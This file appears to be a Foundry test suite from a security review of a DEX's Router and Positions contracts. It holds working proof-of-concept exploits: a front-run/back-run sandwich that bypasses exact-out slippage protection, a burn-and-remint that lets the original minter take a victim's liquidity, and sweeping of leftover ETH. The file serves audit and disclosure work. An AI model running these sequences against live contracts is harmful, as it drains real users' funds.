// SPDX-License-Identifier: UNLICENSED
pragma solidity >=0.8.30;

import {Test, console2} from "forge-std/Test.sol";
import {ERC20} from "solady/tokens/ERC20.sol";
import {Core} from "../../../src/Core.sol";
import {Positions} from "../../../src/Positions.sol";
import {Router, RouteNode, TokenAmount} from "../../../src/Router.sol";
import {PoolKey} from "../../../src/types/poolKey.sol";
import {createConcentratedPoolConfig} from "../../../src/types/poolConfig.sol";
import {PoolBalanceUpdate} from "../../../src/types/poolBalanceUpdate.sol";
import {SqrtRatio} from "../../../src/types/sqrtRatio.sol";
import {tickToSqrtRatio} from "../../../src/math/ticks.sol";

contract Tok is ERC20 {
    function name() public pure override returns (string memory) {
        return "T";
    }

    function symbol() public pure override returns (string memory) {
        return "T";
    }

    function mint(address to, uint256 a) external {
        _mint(to, a);
    }
}

contract S1ReviewTest is Test {
    Core core;
    Positions positions;
    Router router;
    Tok token0;
    Tok token1;
    PoolKey poolKey;

    address lp = makeAddr("lp");
    address victim = makeAddr("victim");
    address attacker = makeAddr("attacker");

    uint64 constant FEE = uint64((uint256(1) << 64) / 2000); // 0.05%
    uint32 constant SPACING = 100;

    function setUp() public {
        core = new Core();
        positions = new Positions(core, address(this), 0, 0);
        router = new Router(core);
        Tok a = new Tok();
        Tok b = new Tok();
        (token0, token1) = address(a) < address(b) ? (a, b) : (b, a);
        poolKey = PoolKey({
            token0: address(token0),
            token1: address(token1),
            config: createConcentratedPoolConfig(FEE, SPACING, address(0))
        });
        core.initializePool(poolKey, 0);

        address[3] memory users = [lp, victim, attacker];
        for (uint256 i; i < 3; i++) {
            token0.mint(users[i], 1_000_000e18);
            token1.mint(users[i], 1_000_000e18);
            vm.startPrank(users[i]);
            token0.approve(address(positions), type(uint256).max);
            token1.approve(address(positions), type(uint256).max);
            token0.approve(address(router), type(uint256).max);
            token1.approve(address(router), type(uint256).max);
            vm.stopPrank();
        }

        // honest concentrated liquidity: +-1% around price 1, ~1000 of each token
        vm.prank(lp);
        positions.mintAndDeposit(poolKey, -10_000, 10_000, 1_000e18, 1_000e18, 0);
    }

    function _victimSwap() internal returns (uint256 paid0, uint256 got1) {
        uint256 b0 = token0.balanceOf(victim);
        uint256 b1 = token1.balanceOf(victim);
        // victim: buy EXACTLY 100 token1, pay at most 105 token0 (the "slippage protection")
        vm.prank(victim);
        router.swap(
            RouteNode({poolKey: poolKey, sqrtRatioLimit: SqrtRatio.wrap(0), skipAhead: 0}),
            TokenAmount({token: address(token1), amount: -100e18}),
            -105e18
        );
        paid0 = b0 - token0.balanceOf(victim);
        got1 = token1.balanceOf(victim) - b1;
    }

    /// claim S1-01
    function test_S1_01_exactOutPartialFillBypassesSlippageThreshold() public {
        // control: without interference the victim gets exactly 100 token1 for ~100.1 token0
        uint256 snap = vm.snapshotState();
        (uint256 cPaid, uint256 cGot) = _victimSwap();
        assertEq(cGot, 100e18, "control: exact out filled");
        assertLt(cPaid, 101e18, "control: fair price");
        vm.revertToState(snap);

        uint256 a0 = token0.balanceOf(attacker);
        uint256 a1 = token1.balanceOf(attacker);

        // --- front-run ---
        vm.startPrank(attacker);
        // 1. buy all token1 in the honest range, parking the price in the empty region below it
        PoolBalanceUpdate u = router.swap(
            RouteNode({poolKey: poolKey, sqrtRatioLimit: tickToSqrtRatio(-20_000_000), skipAhead: 0}),
            TokenAmount({token: address(token0), amount: 100_000e18}),
            type(int256).min
        );
        uint128 bought1 = uint128(-u.delta1());
        // 2. place a dust position far below: ~9e6 wei of token1 that costs ~96e18 token0 to buy out
        (uint256 id,,,) = positions.mintAndDeposit(poolKey, -30_000_000, -29_999_900, 0, 9_000_000, 0);
        vm.stopPrank();

        // --- victim tx executes unchanged, and does NOT revert ---
        (uint256 paid0, uint256 got1) = _victimSwap();

        // --- back-run ---
        vm.startPrank(attacker);
        positions.withdraw(id, poolKey, -30_000_000, -29_999_900, _liq(id));
        router.swap(
            RouteNode({poolKey: poolKey, sqrtRatioLimit: SqrtRatio.wrap(0), skipAhead: 0}),
            TokenAmount({token: address(token1), amount: int128(bought1)}),
            type(int256).min
        );
        vm.stopPrank();

        console2.log("control paid token0     ", cPaid);
        console2.log("control got token1      ", cGot);
        console2.log("victim paid token0      ", paid0);
        console2.log("victim got token1 (wei) ", got1);
        int256 d0 = int256(token0.balanceOf(attacker)) - int256(a0);
        int256 d1 = int256(token1.balanceOf(attacker)) - int256(a1);
        console2.log("attacker token0 delta   ", d0);
        console2.log("attacker token1 delta   ", d1);

        // victim asked for exactly 100e18 token1; got dust, and paid ~the whole max input
        assertLt(got1, 1e10, "victim received dust instead of exact output");
        assertGt(paid0, 90e18, "victim paid >90 token0");
        assertLe(paid0, 105e18, "threshold check passed (within max input)");
        // attacker profits
        assertGt(d0, 90e18, "attacker token0 profit");
        assertGt(d1, -1e10, "attacker token1 only lost dust");
    }

    function _liq(uint256 id) internal view returns (uint128 l) {
        (l,,,,) = positions.getPositionFeesAndLiquidity(id, poolKey, -30_000_000, -29_999_900);
    }

    /// seen S1-S01: no attacker needed - exact-out larger than available liquidity silently under-delivers
    function test_S1_S01_exactOutSilentlyUnderDelivers() public {
        uint256 b1 = token1.balanceOf(victim);
        vm.prank(victim);
        router.swap(
            RouteNode({poolKey: poolKey, sqrtRatioLimit: SqrtRatio.wrap(0), skipAhead: 0}),
            TokenAmount({token: address(token1), amount: -5_000e18}),
            -6_000e18
        );
        uint256 got = token1.balanceOf(victim) - b1;
        console2.log("asked exact out 5000e18, got", got);
        assertLt(got, 1_001e18);
    }

    /// seen S1-S02: RouteNode overload does not validate tokenAmount.token is in the pool; a foreign token is treated as token0
    function test_S1_S02_routeNodeSwapForeignTokenTreatedAsToken0() public {
        uint256 b0 = token0.balanceOf(victim);
        vm.prank(victim);
        router.swap(
            RouteNode({poolKey: poolKey, sqrtRatioLimit: SqrtRatio.wrap(0), skipAhead: 0}),
            TokenAmount({token: address(0xdead), amount: 1e18}),
            type(int256).min
        );
        assertEq(b0 - token0.balanceOf(victim), 1e18, "token0 was spent although 0xdead was specified");
    }

    /// seen S1-S03: burn does not require the position to be empty; original minter can re-mint the id and withdraw
    function test_S1_S03_burnThenRemintByOriginalMinterTakesLiquidity() public {
        bytes32 salt = bytes32(uint256(7));
        vm.startPrank(attacker);
        uint256 id = positions.mint(salt);
        positions.transferFrom(attacker, victim, id);
        vm.stopPrank();

        vm.startPrank(victim);
        (uint128 liq,,) = positions.deposit(id, poolKey, -10_000, 10_000, 10e18, 10e18, 0);
        positions.burn(id);
        vm.stopPrank();

        uint256 b0 = token0.balanceOf(attacker);
        vm.startPrank(attacker);
        assertEq(positions.mint(salt), id);
        positions.withdraw(id, poolKey, -10_000, 10_000, liq);
        vm.stopPrank();
        assertGt(token0.balanceOf(attacker) - b0, 9.9e18);
    }

    /// seen S1-S04: ETH sent with burn (payable, value ignored) is left in the contract and anyone can sweep it
    function test_S1_S04_burnValueIsSweepable() public {
        vm.deal(victim, 1 ether);
        vm.startPrank(victim);
        uint256 id = positions.mint(bytes32(uint256(1)));
        positions.burn{value: 1 ether}(id);
        vm.stopPrank();
        vm.prank(attacker);
        positions.refundNativeToken();
        assertEq(attacker.balance, 1 ether);
    }
}
